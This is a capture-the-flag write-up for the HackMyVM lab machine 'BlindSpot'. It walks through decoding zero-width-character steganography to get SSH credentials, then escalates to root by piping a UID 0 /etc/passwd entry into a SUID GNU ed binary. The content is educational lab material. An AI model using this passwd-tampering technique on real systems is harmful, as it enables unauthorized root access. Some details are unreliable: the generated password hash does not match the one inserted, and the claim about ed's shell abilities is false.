---
title: "BlindSpot | HackMyVM Writeup"
date: 2026-12-13T23:11:45+05:30
description: "HackMyVM BlindSpot writeup covering Unicode steganography, hidden credential extraction, SUID GNU ed abuse, and root privilege escalation."
summary: "Extracted hidden credentials from zero-width Unicode characters in the HTTP response, gained SSH access as 1nv151b13, and abused a SUID-enabled GNU ed binary to modify /etc/passwd and obtain root."
platform: "hackmyvm"
difficulty: "easy"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/BlindSpot.png"
tags: ["linux", "web-enumeration", "unicode-steganography", "zero-width-characters", "information-disclosure", "hidden-data", "binary-extraction", "credential-disclosure", "suid", "gnu-ed", "file-modification", "etc-passwd", "openssl", "root", "privilege-escalation"]
skills: ["nmap", "gobuster", "curl", "xxd", "unicode-analysis", "python", "binary-data-extraction", "binary-to-text", "credential-enumeration", "ssh", "linux-enumeration", "suid-enumeration", "gnu-ed", "openssl", "password-hashing", "etc-passwd", "privilege-escalation"]
comments: false
draft: false
---

## Overview

<img width="680" height="429" alt="BlindSpot" src="/images/writeups/hackmyvm/Blindspot.png" />

BlindSpot is an easy HackMyVM machine that focuses on Unicode steganography, hidden information extraction, credential disclosure, SUID enumeration, and Linux privilege escalation.

The attack chain moves from HTTP response inspection → zero-width Unicode character extraction → hidden flag and SSH credential recovery → SSH access as `1nv151b13` → discovery of a SUID-enabled GNU `ed` binary with an unusual filename → modification of `/etc/passwd` → root access through a newly created UID 0 account.

### Key Vulnerabilities

- Hidden information encoded using zero-width Unicode characters
- Unicode steganography using Zero Width Space (`U+200B`) and Zero Width Joiner (`U+200D`)
- Sensitive information disclosure through the HTTP response
- SSH credentials recoverable from the hidden data
- SUID-enabled GNU `ed` binary with a filename containing a space
- Unauthorized modification of `/etc/passwd` through the privileged editor
- Creation of a new account with UID `0`
- Root privilege escalation through SUID binary abuse

---

## 🔎 Enumeration

### Port Scanning

First, scan the target to identify open ports and running services using Nmap.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.157
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.157
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-13 01:11 -0800
Nmap scan report for 192.168.29.157
Host is up (0.53s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.14.3)
|_http-server-header: Werkzeug/3.1.8 Python/3.14.3
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
MAC Address: 08:00:27:D4:16:C6 (Oracle VirtualBox virtual NIC)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 34.19 seconds
```

We can see that two ports are open:

- **22/tcp – SSH:** Remote login service.
- **80/tcp – HTTP:** Werkzeug web server running on Python.

Let's investigate the web application first.

---

## 🌐 Web Enumeration

### Exploring the Website

Open the target IP address in the browser:

```text
http://192.168.29.157
```

<img width="1918" height="938" alt="Screenshot_2026-12-13_01_14_36" src="https://github.com/user-attachments/assets/7bbf7119-ced6-4ea0-bec9-de629219f725" />

The website displays a simple message: `Flag is not here`.

There is no visible functionality or useful information on the page.

Let's investigate further.

### Directory Enumeration

Use Gobuster to search for hidden directories and files.

```bash
gobuster dir -u http://192.168.29.157 \
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Results:**

```
$ gobuster dir -u http://192.168.29.157 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt           
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.157
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```
The scan completes without finding any interesting directories.

Let's inspect the HTTP response directly using curl.

```bash
curl -s http://192.168.29.157/
```

**Output:**

```text
$ curl -s http://192.168.29.157/                
Flag is not here
```

Nothing interesting is visible in the response.

However, the response may contain hidden information that is not displayed normally in the browser.

### Discovering Hidden Unicode Data

Let's inspect the raw response using `xxd`.

```bash
curl -s http://192.168.29.157/ | xxd
```

**Interesting output:**

```text
$ curl -s http://192.168.29.157/ | xxd
00000000: 466c 6167 2069 7320 6e6f 7420 6865 7265  Flag is not here
00000010: e280 8be2 808d e280 8de2 808b e280 8be2  ................
00000020: 808d e280 8de2 808b e280 8be2 808d e280  ................
00000030: 8de2 808b e280 8de2 808d e280 8be2 808b  ................
00000040: e280 8be2 808d e280 8de2 808b e280 8be2  ................
00000050: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000060: 8de2 808b e280 8be2 808d e280 8de2 808d  ................
00000070: e280 8be2 808d e280 8de2 808d e280 8de2  ................
00000080: 808b e280 8de2 808d e280 8be2 808b e280  ................
00000090: 8de2 808d e280 8be2 808b e280 8be2 808d  ................
000000a0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000000b0: 808d e280 8de2 808b e280 8be2 808d e280  ................
000000c0: 8de2 808d e280 8be2 808d e280 8de2 808b  ................
000000d0: e280 8be2 808b e280 8de2 808d e280 8be2  ................
000000e0: 808b e280 8be2 808d e280 8be2 808b e280  ................
000000f0: 8de2 808d e280 8be2 808d e280 8be2 808d  ................
00000100: e280 8be2 808b e280 8de2 808d e280 8be2  ................
00000110: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000120: 8de2 808b e280 8be2 808b e280 8de2 808b  ................
00000130: e280 8be2 808b e280 8de2 808d e280 8be2  ................
00000140: 808b e280 8be2 808d e280 8be2 808b e280  ................
00000150: 8de2 808d e280 8be2 808b e280 8de2 808d  ................
00000160: e280 8be2 808b e280 8de2 808d e280 8de2  ................
00000170: 808b e280 8de2 808b e280 8be2 808d e280  ................
00000180: 8de2 808b e280 8de2 808b e280 8be2 808d  ................
00000190: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000001a0: 808d e280 8de2 808b e280 8be2 808d e280  ................
000001b0: 8de2 808d e280 8be2 808d e280 8de2 808b  ................
000001c0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000001d0: 808b e280 8be2 808d e280 8be2 808d e280  ................
000001e0: 8de2 808d e280 8be2 808b e280 8de2 808d  ................
000001f0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
00000200: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000210: 8de2 808b e280 8be2 808b e280 8de2 808b  ................
00000220: e280 8be2 808d e280 8de2 808b e280 8de2  ................
00000230: 808d e280 8be2 808b e280 8be2 808d e280  ................
00000240: 8de2 808b e280 8be2 808d e280 8be2 808d  ................
00000250: e280 8be2 808d e280 8de2 808d e280 8de2  ................
00000260: 808d e280 8be2 808d                      ........
```

Now we can observe something interesting.

The visible message is followed by invisible Unicode characters.

Two important characters appear repeatedly:

| Unicode | Character | Meaning |
|---|---|---|
| `U+200B` | Zero Width Space | Invisible character |
| `U+200D` | Zero Width Joiner | Invisible character |

Their UTF-8 representations are:

- `E2 80 8B` – Zero Width Space
- `E2 80 8D` – Zero Width Joiner

These characters can be used to represent binary data:

- Zero Width Space (`U+200B`) → `0`
- Zero Width Joiner (`U+200D`) → `1`

This suggests that the website is hiding information using Unicode steganography.

We can extract these characters, convert them into binary, and decode the resulting bytes.

### Extracting the Hidden Flag

Let's create a Python script to extract and decode the hidden data.

> script.py

```python
import requests

url = "http://192.168.29.157/"

response = requests.get(url)
text = response.text

# Extract zero-width binary characters
bits = ""

for char in text:
    if char == "\u200b":
        bits += "0"
    elif char == "\u200d":
        bits += "1"

print("[+] Extracted bits:", len(bits))
print("[+] Binary:", bits)

# Convert binary into bytes
decoded = ""
for i in range(0, len(bits) - 7, 8):
    byte = bits[i:i+8]
    decoded += chr(int(byte, 2))

print("[+] Decoded text:", decoded)
```

Run the script:

```text
$ python3  script.py                  
[+] Extracted bits: 200
[+] Binary: 01100110011011000110000101100111011110110011000101101110011101100011000100110101001100010110001000110001001100110011101001101001011011100111011001101001011100110110100101100010011011000110010101111101
[+] Decoded text: flag{1nv151b13:invisible}
```

Great! We successfully extracted the hidden flag: `flag{1nv151b13:invisible}`

The decoded value also reveals a possible SSH username and password.

- Username: `1nv151b13`
- Password: `invisible`

---

## 🐚 Initial Access – 1nv151b13

### SSH Login

Now let's use the recovered credentials to connect to the target through SSH.

```bash
ssh 1nv151b13@192.168.29.157
```

Enter the recovered password when prompted.

```text
$ ssh 1nv151b13@192.168.29.157
1nv151b13@192.168.29.157's password: 
              _                          
__      _____| | ___ ___  _ __ ___   ___ 
\ \ /\ / / _ \ |/ __/ _ \| '_ ` _ \ / _ \
 \ V  V /  __/ | (_| (_) | | | | | |  __/
  \_/\_/ \___|_|\___\___/|_| |_| |_|\___|

1nv151b13@BlindSpot:~$ id ; whoami ;hostname 
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)
1nv151b13
BlindSpot
1nv151b13@BlindSpot:~$ 
```

We have successfully obtained SSH access as `1nv151b13`.

### Local User Enumeration

Let's identify the users available on the system.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
1nv151b13@BlindSpot:~$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
1nv151b13:x:1000:1000::/home/1nv151b13:/bin/bash
1nv151b13@BlindSpot:~$ 
```

Only two interactive users are visible:

- `1nv151b13`
- `root`

Our next objective is to escalate privileges to root.

---

## 👑 Privilege Escalation – 1nv151b13 to root

### Checking Sudo Permissions

First, check whether the current user can execute any commands through sudo.

```bash
sudo -l
```

**Output:**

```text
1nv151b13@BlindSpot:~$ sudo -l

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

For security reasons, the password you type will not be visible.

[sudo] password for 1nv151b13: 
Sorry, user 1nv151b13 may not run sudo on BlindSpot.
1nv151b13@BlindSpot:~$
```

We cannot use sudo to escalate privileges.

Let's investigate SUID-enabled files instead.

### Discovering an Interesting SUID Binary

Run the following command to enumerate SUID files:

```bash
find / -type f -perm -4000 -print 2>/dev/null | cat -A
```

**Output:**

```text
1nv151b13@BlindSpot:~$ find /  -type f -perm -4000 -print 2>/dev/null | cat -A
/bin/umount$
/bin/bbsuid$
/bin/mount$
/usr/bin/ $
/usr/bin/expiry$
/usr/bin/chsh$
/usr/bin/chage$
/usr/bin/passwd$
/usr/bin/gpasswd$
/usr/bin/sudo$
/usr/bin/chfn$
1nv151b13@BlindSpot:~$
```

One entry looks unusual:

```text
/usr/bin/ $
         ^ space 
```

Notice the space after the final slash.

This indicates that the executable has a filename consisting of a single space which make it hidden from others.

Let's inspect it.

```bash
'/usr/bin/ ' --help
```

The help output identifies the program as GNU `ed`, a line-oriented text editor.

Unlike restricted `red`, GNU `ed` supports editing files but can't executing shell commands. However, the important point here is that this particular binary is SUID-enabled.

Because it runs with elevated privileges, we should investigate whether it can modify sensitive system files.

### Exploiting the SUID GNU ed Binary

The SUID binary allows us to edit files with the privileges of its owner.

Since the objective is to obtain root access, we can modify `/etc/passwd` by adding a new user with UID `0`.

First, generate a password hash on our attacking machine.

```bash
openssl passwd -1 123456
```

output:

```text
$ openssl passwd -1 123456
$1$fN6eRPLK$6faGyqABrUtn7raS2lRJC.
```

Next, prepare a new `/etc/passwd` entry.

The general format is:

```text
username:password_hash:UID:GID:comment:home_directory:shell
```

Our entry is:

```text
zer0arc4:$1$ZEkNKVnY$cLbzZNKdrENeA5lKtREjz0:0:0::/root:/bin/bash
```

The important part is:`UID: 0` and `GID: 0`.

UID `0` identifies the root account.

Now use the SUID-enabled editor to append the entry to `/etc/passwd`.

```bash
printf 'a\nzer0arc4:$1$ZEkNKVnY$cLbzZNKdrENeA5lKtREjz0:0:0::/root:/bin/bash\n.\nw\nq\n' | '/usr/bin/ ' /etc/passwd
```

Let's verify that the new entry has been added.

```bash
cat /etc/passwd | grep zer0arc4
```

**Output:**

```text
1nv151b13@BlindSpot:~$ printf 'a\nzer0arc4:$1$ZEkNKVnY$cLbzZNKdrENeA5lKtREjz0:0:0::/root:/bin/bash\n.\nw\nq\n' | '/usr/bin/ ' /etc/passwd
846
911
1nv151b13@BlindSpot:~$ cat /etc/passwd | grep zer0arc4
zer0arc4:$1$ZEkNKVnY$cLbzZNKdrENeA5lKtREjz0:0:0::/root:/bin/bash
1nv151b13@BlindSpot:~$
```

The new account has been successfully added with UID `0`.

### Obtaining Root Access

Now switch to the newly created account:

```bash
su zer0arc4
```

Enter the password corresponding to the hash.


```text
1nv151b13@BlindSpot:~$ su zer0arc4
Password: 
root@BlindSpot:# id ; whoami ; hostname 
uid=0(root) gid=0(root) groups=0(root)
root
BlindSpot
root@BlindSpot:
```

<badge color="success">Root access obtained</badge>

We have successfully escalated from `1nv151b13` to `root` by abusing the SUID-enabled GNU `ed` binary.

---

## 🏁 Flags

### User Flag

```bash
cat /home/1nv151b13/user.txt
```

```text
root@BlindSpot:~# cat /home/1nv151b13/user.txt 
flag{user-1f1ae47bd96611161d31fc**********}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
root@BlindSpot:~# cat /root/root.txt 
flag{root-8083a5afb210d1ec338497**********}
```

----

## 🚀 Key Takeaways

- **Unicode Steganography:** Invisible Unicode characters can carry hidden information inside an otherwise normal-looking HTTP response.
- **Binary Extraction:** Hexadecimal inspection and Python scripting can help identify and decode hidden data.
- **SUID Enumeration:** Unusual SUID-enabled binaries and filenames should always be investigated.
- **GNU ed Abuse:** A privileged text editor can become dangerous when it allows unauthorized modification of sensitive system files.
- **Account Security:** Protecting critical system files such as `/etc/passwd` is essential to prevent privilege escalation.


Learn → Break → Defend → Repeat.

